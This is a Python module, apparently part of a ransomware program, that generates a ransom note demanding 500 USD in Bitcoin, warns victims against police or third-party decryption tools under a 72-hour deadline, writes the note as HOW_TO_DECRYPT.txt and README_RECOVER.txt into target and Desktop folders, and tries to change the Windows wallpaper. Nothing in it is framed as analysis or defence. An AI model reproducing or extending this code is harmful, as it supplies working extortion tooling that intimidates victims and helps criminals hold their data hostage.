"""ransomnote.py - 勒索信投递

在加密目录及桌面/用户根目录投递勒索信（README 风格），
内容包含支付指引、联系地址、恢复说明。
"""
from __future__ import annotations

import os
from typing import List, Optional

NOTE_FILENAMES = ["HOW_TO_DECRYPT.txt", "README_RECOVER.txt"]
DESKTOP_NOTE = "HOW_TO_DECRYPT.txt"

DEFAULT_WALLET = "bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"   # 占位 BTC 地址
DEFAULT_CONTACT = "decrypt-service@protonmail.com"


def build_note(
    wallet: str = DEFAULT_WALLET,
    contact: str = DEFAULT_CONTACT,
    amount_usd: str = "500",
    deadline_hours: int = 72,
) -> str:
    """生成勒索信正文。"""
    return f"""==========================================================
              YOUR FILES ARE ENCRYPTED
==========================================================

All of your documents, photos, databases and other important
files have been encrypted with AES-256 and RSA-2048.

The only way to recover your files is to purchase the private
decryption key from us.

----------------------------------------------------------
 HOW TO RECOVER YOUR FILES
----------------------------------------------------------
1. Send {amount_usd} USD in Bitcoin to the wallet below:
     {wallet}

2. After payment, email us at:
     {contact}

3. Include the following ID in your email:
     [ID auto-generated at runtime]

4. You will receive the decryption tool and private key
   within 12 hours of confirmed payment.

----------------------------------------------------------
 WARNINGS
----------------------------------------------------------
* Do NOT rename or modify encrypted files.
* Do NOT try third-party decryption tools - you will corrupt
  your data permanently.
* Do NOT contact law enforcement - the private key will be
  destroyed if payment is not made within {deadline_hours} hours.
* We are the only ones who hold the private key.

==========================================================
"""


def drop_note(
    directory: str,
    wallet: str = DEFAULT_WALLET,
    contact: str = DEFAULT_CONTACT,
    note_id: str = "",
) -> List[str]:
    """在指定目录投递勒索信，返回写入的文件路径列表。"""
    body = build_note(wallet, contact)
    if note_id:
        body = body.replace("[ID auto-generated at runtime]", note_id)

    written: List[str] = []
    for name in NOTE_FILENAMES:
        fp = os.path.join(directory, name)
        try:
            with open(fp, "w", encoding="utf-8") as f:
                f.write(body)
            written.append(fp)
        except OSError:
            continue
    return written


def drop_notes_everywhere(
    roots: List[str],
    wallet: str = DEFAULT_WALLET,
    contact: str = DEFAULT_CONTACT,
    note_id: str = "",
) -> List[str]:
    """向多个根目录（含桌面）投递勒索信，返回所有写入路径。"""
    written: List[str] = []
    seen = set()
    for root in roots:
        root = os.path.normpath(root)
        if root in seen:
            continue
        seen.add(root)
        if os.path.isdir(root):
            written.extend(drop_note(root, wallet, contact, note_id))
        # 桌面
        desktop = os.path.join(root, "Desktop")
        if os.path.isdir(desktop):
            written.extend(drop_note(desktop, wallet, contact, note_id))
    return written


def change_wallpaper(text: str) -> None:
    """Windows 下修改桌面壁纸为勒索提示（可选，失败静默）。"""
    import ctypes
    try:
        ctypes.windll.user32.SystemParametersInfoW(20, 0, text, 3)
    except Exception:  # noqa: BLE001
        pass
